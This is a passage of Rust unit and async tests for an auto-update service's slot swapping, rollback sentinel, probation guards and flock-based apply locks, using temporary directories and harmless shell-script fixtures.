        assert_eq!(
            slot_mgr.detect_active_slot().unwrap(),
            BinarySlot::SlotB,
            "pointer must be unchanged when the intent write fails"
        );
        assert_eq!(
            sentinel.load_state().status,
            SentinelStatus::InProbation,
            "state must still be InProbation (consistent pair, no split-brain)"
        );
    }

    #[tokio::test]
    async fn apply_silent_update_suppressed_during_probation_at_entry() {
        // #4264 H2b defence in depth: the guard lives inside the apply
        // entry point itself, not only in the cycle wrapper — a direct
        // apply_silent_update call during probation must not dispatch.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_EXIT_ON_SWAP");

        let marker = temp_dir.path().join("hook-ran");
        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, format!("#!/bin/sh\ntouch {}\n", marker.display())).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let commit = MainCommitInfo {
            sha: "fedcba9876543210fedcba9876543210fedcba98".to_string(),
            short_sha: "fedcba9".to_string(),
            title: "test: apply entry guard".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/fedcba9".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let report = service.apply_silent_update(&commit).await.unwrap();
        assert_eq!(report.status, "probation_pending");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert!(!marker.exists(), "hook must not dispatch during probation");
        assert!(!temp_dir.path().join(".last_main_sha").exists());
        assert_eq!(sentinel.load_state().status, SentinelStatus::InProbation);
    }

    #[tokio::test]
    async fn apply_suppressed_when_sentinel_state_unreadable() {
        // #4264 H2b: a corrupt sentinel state file must fail closed
        // (state_unreadable), never silently default to Idle and dispatch.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        std::fs::write(temp_dir.path().join("sentinel.json"), "{not json").unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let service =
            AutoUpdateService::with_current_version("0.2.27").with_resilience(slot_mgr, sentinel);
        let commit = MainCommitInfo {
            sha: "fedcba9876543210fedcba9876543210fedcba98".to_string(),
            short_sha: "fedcba9".to_string(),
            title: "test: corrupt sentinel state".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/fedcba9".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let report = service.apply_silent_update(&commit).await.unwrap();
        assert_eq!(report.status, "state_unreadable");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert!(!temp_dir.path().join(".last_main_sha").exists());
    }

    #[cfg(unix)]
    #[test]
    fn cancel_with_blocked_marker_leaves_previous_active_and_idle() {
        // #4264 H1c: marker write fails AFTER the symlink flip. Cancel must
        // return Err, keep the Idle intent (pointer already off candidate),
        // and leave detect_active_slot() == previous — no re-armed
        // InProbation over the previous binary.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        // Block the marker tmp path with a directory so the marker write
        // fails after the link flip inside atomic_rollback.
        let marker_tmp = slot_mgr.active_slot_marker().with_extension("tmp");
        std::fs::create_dir_all(&marker_tmp).unwrap();
        let result = sentinel.cancel_probation(&slot_mgr, "hook launch failed");
        let _ = std::fs::remove_dir_all(&marker_tmp);

        assert!(result.is_err(), "blocked marker write must fail the cancel");
        assert_eq!(
            slot_mgr.detect_active_slot().unwrap(),
            BinarySlot::SlotA,
            "pointer must be on the previous slot after the flip"
        );
        assert_eq!(
            sentinel.load_state().status,
            SentinelStatus::Idle,
            "Idle intent stays when the pointer already left the candidate"
        );
    }

    #[tokio::test]
    async fn health_gate_self_heals_stale_probation_without_charging_candidate() {
        // #4264 H1c: InProbation recorded but pointer already on the
        // previous slot (partial restore from an earlier crash). Gate
        // entry must disarm to Idle and skip — no commit of the wrong
        // binary, no punitive rollback/failure charge.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();
        // Simulate the partial restore: pointer back on A, state still armed.
        slot_mgr.atomic_rollback(Some(BinarySlot::SlotA)).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        assert_eq!(sentinel.load_state().status, SentinelStatus::InProbation);

        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(true) }, || true)
            .await
            .unwrap();
        assert!(matches!(decision, HealthGateDecision::Skipped));
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::Idle);
        assert_eq!(
            state.consecutive_failures, 0,
            "no failure charge on self-heal"
        );
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
    }

    #[tokio::test]
    async fn apply_entry_reports_update_in_progress_when_lock_held() {
        // #4264 H2b: a live-held apply lock suppresses a second applyer
        // with update_in_progress and zero side effects.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");

        let marker = temp_dir.path().join("hook-ran");
        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, format!("#!/bin/sh\ntouch {}\n", marker.display())).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        let v1_bytes = b"#!/bin/sh\necho 'xavier v0.2.20'\n";
        fs::write(&slot_a_bin, v1_bytes).unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        // Pre-hold the lock with a real flock guard (#4298): a plain
        // lockfile without flock(2) held on its fd no longer contends.
        let _held_lock = sentinel
            .try_acquire_apply_lock()
            .unwrap()
            .expect("test holds the apply lock via a real flock guard");
        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());

        let commit = MainCommitInfo {
            sha: "fedcba9876543210fedcba9876543210fedcba98".to_string(),
            short_sha: "fedcba9".to_string(),
            title: "test: lock contention".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/fedcba9".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let report = service.apply_silent_update(&commit).await.unwrap();
        assert_eq!(report.status, "update_in_progress");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert!(
            !marker.exists(),
            "hook must not dispatch under lock contention"
        );
        assert_eq!(fs::read(&slot_a_bin).unwrap(), v1_bytes);
        assert!(!slot_mgr.slot_binary_path(BinarySlot::SlotB).exists());
        assert!(
            !temp_dir.path().join("sentinel.json").exists(),
            "sentinel state untouched under contention"
        );
        assert!(!temp_dir.path().join(".last_main_sha").exists());
    }

    #[tokio::test]
    async fn stale_apply_lock_is_stolen_and_apply_proceeds() {
        // #4264 H2b, #4298: a leftover lockfile with no flock holder
        // (even one older than the old 30-minute stale rule, with a live
        // pid recorded) does not block — flock(2) on the persistent
        // inode is the lock, not file content/mtime; the apply proceeds.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let lock_path = temp_dir.path().join("update_apply.lock");
        std::fs::write(&lock_path, format!("{} 0\n", std::process::id())).unwrap();
        let old = std::time::SystemTime::now() - std::time::Duration::from_secs(31 * 60);
        std::fs::File::options()
            .write(true)
            .open(&lock_path)
            .unwrap()
            .set_modified(old)
            .unwrap();

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr, sentinel.clone());
        let commit = MainCommitInfo {
            sha: "0123456789abcdef0123456789abcdef01234567".to_string(),
            short_sha: "0123456".to_string(),
            title: "test: stale lock stolen".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/0123456".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let report = service.apply_silent_update(&commit).await.unwrap();
        assert_eq!(
            report.status, "detected_no_hook",
            "stale lock must not block"
        );
        assert!(
            lock_path.exists(),
            "lockfile persists on disk after the apply guard drops (flock, no unlink-on-drop, #4298)"
        );
        assert!(
            sentinel.try_acquire_apply_lock().unwrap().is_some(),
            "second acquire succeeds after the apply guard dropped"
        );
    }

    #[test]
    fn apply_lock_released_on_drop() {
        // #4264 H2b: RAII release — a second acquisition is blocked while
        // held and succeeds after drop.
        let temp_dir = tempfile::tempdir().unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let first = sentinel
            .try_acquire_apply_lock()
            .unwrap()
            .expect("first acquire succeeds");
        assert!(
            sentinel.try_acquire_apply_lock().unwrap().is_none(),
            "second acquire must be contended while held"
        );
        drop(first);
        assert!(
            sentinel.try_acquire_apply_lock().unwrap().is_some(),
            "acquire succeeds again after drop"
        );
    }

    #[cfg(unix)]
    #[test]
    fn trigger_rollback_persists_accounting_despite_marker_failure() {
        // #4264 M-2: marker write fails after the pointer flip; the
        // persisted state must still be RolledBack with the failure
        // counted — never stranded InProbation in-process.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        let marker_tmp = slot_mgr.active_slot_marker().with_extension("tmp");
        std::fs::create_dir_all(&marker_tmp).unwrap();
        let decision = sentinel
            .trigger_rollback(&slot_mgr, "marker failure fixture")
            .unwrap();
        let _ = std::fs::remove_dir_all(&marker_tmp);

        assert!(matches!(decision, HealthGateDecision::RolledBack { .. }));
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::RolledBack);
        assert_eq!(state.consecutive_failures, 1);
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
    }

    #[tokio::test]
    async fn idle_interrupted_cancel_is_disarmed_at_gate_entry() {
        // #4264 M-3: Idle intent persisted, candidate slot still active
        // (crash mid-cancel). Gate entry disarms to the backup slot and
        // clears candidate fields without charging failures.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        // Craft the interrupted-cancel fingerprint: Idle + candidate fields.
        let crafted = SentinelState {
            status: SentinelStatus::Idle,
            candidate_sha: "candidate-sha".to_string(),
            previous_sha: "previous-sha".to_string(),
            active_slot: "slot_b".to_string(),
            backup_slot: "slot_a".to_string(),
            ..SentinelState::default()
        };
        sentinel.save_state(&crafted).unwrap();

        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(true) }, || true)
            .await
            .unwrap();
        assert!(matches!(decision, HealthGateDecision::Skipped));
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::Idle);
        assert!(state.candidate_sha.is_empty(), "candidate fields cleared");
        assert!(state.previous_sha.is_empty());
        assert_eq!(state.consecutive_failures, 0, "no failure charge on disarm");
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
    }

    #[tokio::test]
    async fn normal_idle_state_is_untouched_by_disarm() {
        // #4264 M-3 false-positive guard: plain Idle with no candidate
        // fingerprint passes through the gate untouched.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        let idle = SentinelState {
            previous_sha: "keep-me".to_string(),
            ..SentinelState::default()
        };
        sentinel.save_state(&idle).unwrap();

        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(true) }, || true)
            .await
            .unwrap();
        assert!(matches!(decision, HealthGateDecision::Skipped));
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::Idle);
        assert_eq!(state.previous_sha, "keep-me");
    }

    #[tokio::test]
    async fn release_cycle_suppressed_during_probation_without_fetch() {
        // #4264 H2b Low: run_release_update_cycle guard fires before any
        // fetch (unreachable release URL proves no network was attempted).
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.set("XAVIER_UPDATE_MODE", "release");

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        sentinel
            .start_probation("v9.9.9", "v0.0.1", "slot_b", "slot_a")
            .unwrap();
        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_latest_release_url("http://127.0.0.1:1/unreachable")
            .with_resilience(slot_mgr, sentinel);
        let report = service.run_release_update_cycle().await.unwrap();
        assert_eq!(report.status, "probation_pending");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
    }

    #[test]
    fn apply_lock_drop_does_not_remove_successor_lock() {
        // #4264 M-R5-1, #4298: under flock(2) Drop never unlinks the
        // lockfile by path, so a suspended holder (A) whose file was
        // removed and replaced by a successor (B) cannot delete B's
        // fresh lockfile on drop.
        let temp_dir = tempfile::tempdir().unwrap();
        let state_file = temp_dir.path().join("sentinel.json");
        let sentinel_a = RollbackSentinel::with_config(SentinelConfig {
            state_file: state_file.clone(),
            ..SentinelConfig::default()
        });
        let sentinel_b = RollbackSentinel::with_config(SentinelConfig {
            state_file: state_file.clone(),
            ..SentinelConfig::default()
        });
        let lock_path = temp_dir.path().join("update_apply.lock");

        let guard_a = sentinel_a
            .try_acquire_apply_lock()
            .unwrap()
            .expect("A acquires");
        // Simulate steal: A's file unlinked (stale rule), B claims fresh.
        std::fs::remove_file(&lock_path).unwrap();
        let guard_b = sentinel_b
            .try_acquire_apply_lock()
            .unwrap()
            .expect("B acquires after steal");
        drop(guard_a);
        assert!(
            lock_path.exists(),
            "A's drop must not delete B's fresh lockfile"
        );
        assert!(
            sentinel_a.try_acquire_apply_lock().unwrap().is_none(),
            "C still contended while B holds"
        );
        drop(guard_b);
        assert!(
            lock_path.exists(),
            "lockfile persists after B's drop: the flock is released by fd close, never unlink-on-drop (#4298)"
        );
        assert!(
            sentinel_b.try_acquire_apply_lock().unwrap().is_some(),
            "second acquire succeeds after B's drop"
        );
    }

    #[test]
    fn dead_pid_apply_lock_is_stolen() {
        // #4264 test pin (d): fresh-mtime lockfile with a dead pid is stolen.
        let temp_dir = tempfile::tempdir().unwrap();
        let (program, args): (&str, &[&str]) = if cfg!(windows) {
            ("cmd", &["/C", "exit 0"])
        } else {
            ("true", &[])
        };
        let mut child = std::process::Command::new(program)
            .args(args)
            .spawn()
            .expect("spawn short-lived child");
        let dead_pid = child.id();
        child.wait().expect("reap short-lived child");
        let lock_path = temp_dir.path().join("update_apply.lock");
        std::fs::write(&lock_path, format!("{dead_pid}:0:dead-token\n")).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let acquired = sentinel.try_acquire_apply_lock().unwrap();
        assert!(
            acquired.is_some(),
            "dead-pid lockfile must be stolen (pid {dead_pid})"
        );
        drop(acquired);
    }

    #[cfg(unix)]
    #[test]
    fn trigger_rollback_preflip_failure_restores_inprobation_and_errors() {
        // #4264 M-R5-2: AtomicRename backup missing -> rollback fails
        // before any pointer flip. trigger_rollback must return Err and
        // persist InProbation with the incremented failure count, so the
        // guard keeps suppressing instead of trusting a RolledBack state
        // while the candidate binary is still active.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier")
            .unwrap()
            .with_swap_mode(SwapMode::AtomicRename);
        let candidate_bytes = b"candidate-binary-bytes";
        fs::write(slot_mgr.active_binary_path(), candidate_bytes).unwrap();
        fs::write(slot_mgr.active_slot_marker(), "slot_b").unwrap();
        assert!(!slot_mgr.backup_binary_path().exists());

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        let err = sentinel
            .trigger_rollback(&slot_mgr, "pre-flip failure fixture")
            .expect_err("pre-flip rollback failure must propagate");
        assert!(
            err.to_string().contains("before pointer flip"),
            "unexpected error: {err}"
        );
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::InProbation);
        assert_eq!(state.consecutive_failures, 1, "accounting not lost");
        assert_eq!(
            fs::read(slot_mgr.active_binary_path()).unwrap(),
            candidate_bytes
        );
    }

    #[tokio::test]
    async fn guard_copy_disarm_fires_on_apply_entry() {
        // #4264 test pin (a): the suppression guard (not the gate) disarms
        // an interrupted cancel on the apply entry path.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let crafted = SentinelState {
            status: SentinelStatus::Idle,
            candidate_sha: "candidate-sha".to_string(),
            previous_sha: "previous-sha".to_string(),
            active_slot: "slot_b".to_string(),
            backup_slot: "slot_a".to_string(),
            ..SentinelState::default()
        };
        sentinel.save_state(&crafted).unwrap();

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let commit = MainCommitInfo {
            sha: "fedcba9876543210fedcba9876543210fedcba98".to_string(),
            short_sha: "fedcba9".to_string(),
            title: "test: guard disarm".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/fedcba9".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let report = service.apply_silent_update(&commit).await.unwrap();
        assert_eq!(
            report.status, "detected_no_hook",
            "apply proceeds after disarm"
        );
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        let state = sentinel.load_state();
        assert!(state.candidate_sha.is_empty(), "candidate fields cleared");
        assert!(state.previous_sha.is_empty());
    }

    #[tokio::test]
    async fn apply_suppressed_when_interrupted_cancel_cannot_disarm() {
        // #4264 L-2: fingerprint present but backup binary missing ->
        // fail-closed suppression (state_unreadable), no dispatch.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");

        let marker = temp_dir.path().join("hook-ran");
        let hook = write_hook(
            temp_dir.path(),
            &format!("echo ran > \"{}\"", marker.display()),
        );
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        // Candidate slot B active; backup slot A binary deliberately absent.
        let slot_b_bin = slot_mgr.slot_binary_path(BinarySlot::SlotB);
        fs::write(&slot_b_bin, b"#!/bin/sh\necho 'xavier v0.2.21'\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&slot_b_bin, fs::Permissions::from_mode(0o755)).unwrap();
            std::os::unix::fs::symlink(&slot_b_bin, slot_mgr.active_binary_path()).unwrap();
        }
        #[cfg(not(unix))]
        fs::write(slot_mgr.active_slot_marker(), "slot_b").unwrap();
        assert!(!slot_mgr.slot_binary_path(BinarySlot::SlotA).exists());

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let crafted = SentinelState {
            status: SentinelStatus::Idle,
            candidate_sha: "candidate-sha".to_string(),
            previous_sha: "previous-sha".to_string(),
            active_slot: "slot_b".to_string(),
            backup_slot: "slot_a".to_string(),
            ..SentinelState::default()
        };
        sentinel.save_state(&crafted).unwrap();

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel);
        let commit = MainCommitInfo {
            sha: "fedcba9876543210fedcba9876543210fedcba98".to_string(),
            short_sha: "fedcba9".to_string(),
            title: "test: L-2 suppression".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/fedcba9".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let report = service.apply_silent_update(&commit).await.unwrap();
        assert_eq!(report.status, "state_unreadable");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert!(
            !marker.exists(),
            "hook must not dispatch when disarm impossible"
        );
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);
    }

    #[tokio::test]
    async fn release_entry_reports_update_in_progress_when_lock_held() {
        // #4264 test pin (b): pre-held lock at the release apply entry ->
        // update_in_progress before any asset/download/stage side effect.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_HOOK");
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        // Hold a real flock guard (#4298): a plain pre-written lockfile
        // without an flocked fd no longer contends the release entry.
        let _held_lock = sentinel
            .try_acquire_apply_lock()
            .unwrap()
            .expect("test holds the apply lock via a real flock guard");
        let service = AutoUpdateService::with_current_version("0.2.24")
            .with_resilience(slot_mgr.clone(), sentinel);
        let release = GitHubRelease {
            tag_name: "v9.9.9".to_string(),
            html_url: "https://example.com/releases/v9.9.9".to_string(),
            body: None,
            assets: Vec::new(),
        };
        let report = service.apply_release_update(&release).await.unwrap();
        assert_eq!(report.status, "update_in_progress");
        assert!(!report.applied);
        assert!(
            !slot_mgr.slot_binary_path(BinarySlot::SlotB).exists(),
            "no slot writes under lock contention"
        );
        let staging_entries = std::fs::read_dir(slot_mgr.config().staging_dir.clone())
            .map(|rd| rd.count())
            .unwrap_or(0);
        assert_eq!(staging_entries, 0, "no staged artifacts under contention");
    }

    /// Build a slot fixture with the candidate swapped into SlotB and a
    /// crafted sentinel state; optionally remove the SlotA backup binary.
    #[cfg(unix)]
    fn interrupted_candidate_fixture(
        temp_dir: &Path,
        status: SentinelStatus,
        quarantine_until_secs: Option<u64>,
        backup_present: bool,
    ) -> (SlotManager, RollbackSentinel) {
        let slot_mgr = SlotManager::new(temp_dir, "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        if backup_present {
            fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
            fs::set_permissions(&slot_a_bin, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let slot_b_bin = slot_mgr.slot_binary_path(BinarySlot::SlotB);
        fs::write(&slot_b_bin, b"#!/bin/sh\necho 'xavier v0.2.21'\n").unwrap();
        fs::set_permissions(&slot_b_bin, std::fs::Permissions::from_mode(0o755)).unwrap();
